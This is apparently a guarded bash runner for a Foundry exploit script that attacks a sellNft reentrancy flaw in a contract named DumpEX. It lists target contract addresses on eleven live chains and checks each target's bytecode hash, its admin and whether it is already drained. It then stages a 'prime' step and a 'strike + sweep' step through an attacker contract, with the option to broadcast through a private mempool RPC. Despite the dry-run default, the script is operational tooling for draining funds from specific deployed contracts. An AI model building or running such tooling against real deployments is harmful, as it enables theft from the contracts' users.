#!/usr/bin/env bash
# Guarded Foundry runner for EX-177 DumpEX sellNft reentrancy (multi-chain).
# DEFAULT IS DRY-RUN/SIMULATION (no --broadcast).
# Broadcast requires BOTH explicit --broadcast AND CONFIRM_BROADCAST=YES.
# Required env names:
#   RPC_URL      target-chain RPC (chain id maps to verified DumpEX deployment)
#   STAGE        1 = deploy Attacker + optional topup + prime; 2 = strike + sweep
#   PRIVATE_KEY  only for broadcast; dry-run generates an ephemeral local key
#   ATTACKER_ADDRESS  required for STAGE=2 (printed by STAGE=1 broadcast output)
# Optional: PRIVATE_RPC_URL (private/mempool-protected RPC used when broadcasting).
# NO-GO economics: max net < $1 on any chain, total positive < $5, bridge costs > profit.
# Never commit keys or key-bearing RPC URLs.
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
RPC_URL="${RPC_URL:-https://rpc.gnosischain.com}"
STAGE="${STAGE:-}"
if [[ -z "$STAGE" || ( "$STAGE" != "1" && "$STAGE" != "2" ) ]]; then
  echo "ABORT: set STAGE=1 (prime, wait k blocks) or STAGE=2 (strike+sweep)" >&2
  exit 2
fi
export STAGE

CHAIN=$(cast chain-id --rpc-url "$RPC_URL")
case "$CHAIN" in
  1|10|25|56|100|137|250|8453|42161|43114|59144) : ;;
  *) echo "ABORT: unsupported chain id $CHAIN" >&2; exit 3 ;;
esac

# Map DumpEX address and expected code length/hash prefix by chain id.
case "$CHAIN" in
  1) DUMP=0xbc06b693a1b6a02739ea7c6b3d3660bcea3fd186; LEN=9632; PREFIX=0x3ac75f76df ;;
  42161) DUMP=0xA570F965681D15A2b760Adda2693d624295221d4; LEN=9632; PREFIX=0x3ac75f76df ;;
  10) DUMP=0x404df8Bc73d3632338C4E43c4971BF469a849D79; LEN=9632; PREFIX=0x3ac75f76df ;;
  8453) DUMP=0xAB6aab4eb37fa4309cF22E6E65a16426fDd8E4C7; LEN=9632; PREFIX=0x3ac75f76df ;;
  56) DUMP=0xAB6aab4eb37fa4309cF22E6E65a16426fDd8E4C7; LEN=9632; PREFIX=0x1c7866c7c6 ;;
  137) DUMP=0xab6aab4eb37fa4309cf22e6e65a16426fdd8e4c7; LEN=9632; PREFIX=0x28e6947168 ;;
  43114) DUMP=0xAB6aab4eb37fa4309cF22E6E65a16426fDd8E4C7; LEN=9632; PREFIX=0xd58ca3dba8 ;;
  250) DUMP=0xab6aab4eb37fa4309cf22e6e65a16426fdd8e4c7; LEN=9993; PREFIX=0x23b84ca05d ;;
  100) DUMP=0x35629b4749e0bF0396A11bD626CeD54c6A4c2F55; LEN=9632; PREFIX=0xd58ca3dba8 ;;
  59144) DUMP=0xffadfa2855513f353b10cbbaad23c7d8dba5a068; LEN=9993; PREFIX=0x23b84ca05d ;;
  25) DUMP=0x404df8Bc73d3632338C4E43c4971BF469a849D79; LEN=9632; PREFIX=0x1c7866c7c6 ;;
esac

CODE=$(cast code "$DUMP" --rpc-url "$RPC_URL")
CODE_LEN=$(( (${#CODE} - 2) / 2 ))
if [[ "$CODE_LEN" != "$LEN" ]]; then
  echo "ABORT: DumpEX code length $CODE_LEN != $LEN on chain $CHAIN" >&2; exit 4
fi
CODE_HASH=$(cast keccak "$CODE")
if [[ "${CODE_HASH:0:${#PREFIX}}" != "$PREFIX" ]]; then
  echo "ABORT: DumpEX code hash prefix ${CODE_HASH:0:12} != $PREFIX" >&2; exit 4
fi
ADMIN=$(cast call "$DUMP" "admin()(address)" --rpc-url "$RPC_URL")
if [[ "${ADMIN,,}" != "0xb55d5b59f121e497b2833d658a8093b38d3a7c64" ]]; then
  echo "ABORT: admin changed: $ADMIN" >&2; exit 4
fi
BAL=$(cast call "$DUMP" "getNftBuyPrice(address)(uint256)" 0x0000000000000000000000000000000000000000 --rpc-url "$RPC_URL" 2>/dev/null | awk '{print $1}' || true)
BAL_WEI=$(cast balance "$DUMP" --rpc-url "$RPC_URL" | awk '{print $1}')
if [[ "$BAL_WEI" == "0" ]]; then
  echo "ABORT: DumpEX native balance is 0 (already drained)" >&2; exit 4
fi
echo "preflight: chain=$CHAIN dumpEX=$DUMP code_len=$CODE_LEN code_hash=$CODE_HASH admin=$ADMIN balanceWei=$BAL_WEI stage=$STAGE"
echo "preflight: NO-GO economics: best single-chain net ~\$0.00-\$1.00 (Gnosis \$0.9985 optimized); total positive <\$5; bridge fixed cost > profit."

if [[ "$STAGE" == "2" ]]; then
  if [[ -z "${ATTACKER_ADDRESS:-}" ]]; then
    echo "ABORT: STAGE=2 requires ATTACKER_ADDRESS env var from STAGE=1" >&2; exit 2
  fi
  echo "preflight: attacker=$ATTACKER_ADDRESS (must be your deployed Attacker owner by sender)"
fi

BROADCAST=0
for arg in "$@"; do
  if [[ "$arg" == "--broadcast" ]]; then BROADCAST=1; fi
done
if [[ "$BROADCAST" == "1" && "${CONFIRM_BROADCAST:-}" != "YES" ]]; then
  echo "ABORT: --broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 7
fi

if [[ "$BROADCAST" == "1" ]]; then
  if [[ -z "${PRIVATE_KEY:-}" ]]; then
    echo "ABORT: broadcasting requires PRIVATE_KEY env var" >&2; exit 2
  fi
  if [[ -n "${PRIVATE_RPC_URL:-}" ]]; then
    RPC_URL="$PRIVATE_RPC_URL"
    echo "broadcast: using PRIVATE_RPC_URL"
  fi
  export RPC_URL DRY_RUN=0
  CMD=(forge script "${SCRIPT_DIR}/DumpEXExploit.s.sol:DumpEXExploitScript" --rpc-url "$RPC_URL" --broadcast --slow -vvvv)
else
  export PRIVATE_KEY="${PRIVATE_KEY:-$(cast wallet new --json | jq -r ".data[0].private_key")}"
  export RPC_URL DRY_RUN=1
  echo "DRY-RUN: simulating stage $STAGE on $RPC_URL; no transaction will be broadcast."
  CMD=(forge script "${SCRIPT_DIR}/DumpEXExploit.s.sol:DumpEXExploitScript" --rpc-url "$RPC_URL" -vvvv)
fi
cd "$SCRIPT_DIR"
"${CMD[@]}"
